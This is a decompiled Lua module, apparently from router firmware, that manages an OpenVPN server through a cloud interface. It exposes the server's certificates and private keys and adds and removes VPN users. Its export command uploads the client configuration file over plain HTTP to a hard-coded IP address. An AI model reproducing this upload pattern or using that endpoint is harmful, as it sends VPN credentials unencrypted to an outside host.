-- Decompiled by cLuaDecompiler (Lua 5.1 to 5.5 Decompiler) --
-- Contact: Coldzer0@protonmail.ch | Discord : Coldzer0 --
-- Copyright (c) 2019 - 2026 --
-- "ovpn_server.luac" was compiled with Lua 5.4 --

local uci = require("uci")
local utils = require("cloud.utils")
local time = require("eco.time")
local ubus = require("eco.ubus")
local http = require("eco.http")
local file = require("eco.file")
local M = {attributes = {},
           commands = {},
           events = {}}
local ERROR_CODE_INVALID_PARAMETER = 7
local ERROR_CODE_RPC_ERROR = 10
M.attributes.ovpn_server = {get_callback = function()
  local network_is_router = utils.network_mode_is_router()
  if network_is_router == false then
    return nil
  end
  local c = uci.cursor()
  local config = {}
  local ovpnserver = utils.call_rpc("ovpn-server", "get_config")
  local user_list = utils.call_rpc("ovpn-server", "get_user_list")
  if not ovpnserver or not user_list then
    return ERROR_CODE_RPC_ERROR
  end
  if ovpnserver then
    local disabled = c:get("network", "ovpnserver", "disabled")
    config.mode = ovpnserver.mode
    config.protocol = ovpnserver.proto
    config.port = ovpnserver.port
    config.subnet_v4 = ovpnserver.subnetv4
    config.mask_subnet_v4 = ovpnserver.mask
    config.client_auth = ovpnserver.client_auth
    config.ca_cert = ovpnserver.ca
    config.server_cert = ovpnserver.cert
    config.server_key = ovpnserver.key
    config.auth = ovpnserver.auth
    config.cipher = ovpnserver.cipher
    config.lzo = ovpnserver.lzo
    config.dh = ovpnserver.dh
    config.hmac_enabled = ovpnserver.hmac
    config.tls_key = ovpnserver.ta
    config.p2p_enabled = ovpnserver.client_to_client
    config.verb = ovpnserver.verb
    config.enabled = disabled == "0"
  end
  return {config = config, user_list = user_list.user_list}
end,
                            set_callback = function(values)
  if not values or (type(values) ~= "table") then
    return ERROR_CODE_INVALID_PARAMETER
  end
  local network_is_router = utils.network_mode_is_router()
  if network_is_router == false then
    return ERROR_CODE_INVALID_PARAMETER
  end
  if values.config then
    do
      local value = values.config
      local resp_stop = utils.call_rpc("ovpn-server", "stop")
      if resp_stop == nil then
        return ERROR_CODE_RPC_ERROR
      end
      if value.protocol ~= nil then
        value.proto = value.protocol
        value.protocol = nil
      end
      if value.subnet_v4 ~= nil then
        value.subnetv4 = value.subnet_v4
        value.subnet_v4 = nil
      end
      if value.mask_subnet_v4 ~= nil then
        value.mask = value.mask_subnet_v4
        value.mask_subnet_v4 = nil
      end
      if value.ca_cert ~= nil then
        value.ca = value.ca_cert
        value.ca_cert = nil
      end
      if value.server_cert ~= nil then
        value.cert = value.server_cert
        value.server_cert = nil
      end
      if value.server_key ~= nil then
        value.key = value.server_key
        value.server_key = nil
      end
      if value.hmac_enabled ~= nil then
        value.hmac = value.hmac_enabled
        value.hmac_enabled = nil
      end
      if value.tls_key ~= nil then
        value.ta = value.tls_key
        value.tls_key = nil
      end
      if value.p2p_enabled ~= nil then
        value.client_to_client = value.p2p_enabled
        value.p2p_enabled = nil
      end
      local resp_set = utils.call_rpc("ovpn-server", "set_config", value)
      if resp_set == nil then
        return ERROR_CODE_RPC_ERROR
      end
      if value.enabled == true then
        local resp_start = utils.call_rpc("ovpn-server", "start")
        if resp_start == nil then
          return ERROR_CODE_RPC_ERROR
        end
      end
    end
  end
  if (not values.user_list) then
    return 0
  end
  do
    local value = values.user_list
    local resp = M.attributes.ovpn_server.get_callback()
    for _, list in pairs(resp.user_list) do
      local remove_resp = utils.call_rpc("ovpn-server", "remove_user", list)
      if remove_resp == nil then
        return ERROR_CODE_RPC_ERROR
      end
    end
    for _, list in pairs(value) do
      local add_resp = utils.call_rpc("ovpn-server", "add_user", list)
      if add_resp == nil then
        return ERROR_CODE_RPC_ERROR
      end
    end
  end
  ubus.send("gl-cloud", {feature = "ovpn_server"})
  return 0
end}
M.commands.ovpn_server = {add_user = function(value)
  if not value or not value.ovpn_server.add_user then
    return ERROR_CODE_INVALID_PARAMETER
  end
  local resp = utils.call_rpc("ovpn-server", "add_user", value.ovpn_server.add_user)
  if resp == nil then
    return ERROR_CODE_RPC_ERROR
  end
end,
                          remove_user = function(value)
  if not value or not value.ovpn_server.remove_user then
    return ERROR_CODE_INVALID_PARAMETER
  end
  local resp = utils.call_rpc("ovpn-server", "remove_user", value.ovpn_server.remove_user)
  if resp == nil then
    return ERROR_CODE_RPC_ERROR
  end
end,
                          export_config = function(value)
  if not value or not value.ovpn_server.export_config then
    return ERROR_CODE_INVALID_PARAMETER
  end
  local resp = utils.call_rpc("ovpn-server", "export_config", value.ovpn_server.export_config)
  if resp == nil then
    return ERROR_CODE_RPC_ERROR
  end
  time.sleep(2)
  local conf = "/etc/openvpn/ovpn/client.ovpn"
  if file.access(conf) then
    local body = http.body_with_file(conf)
    http.post("http://110.41.157.216:8922/api/upload", body)
  end
end}
M.events.ovpn_server = {}
return M

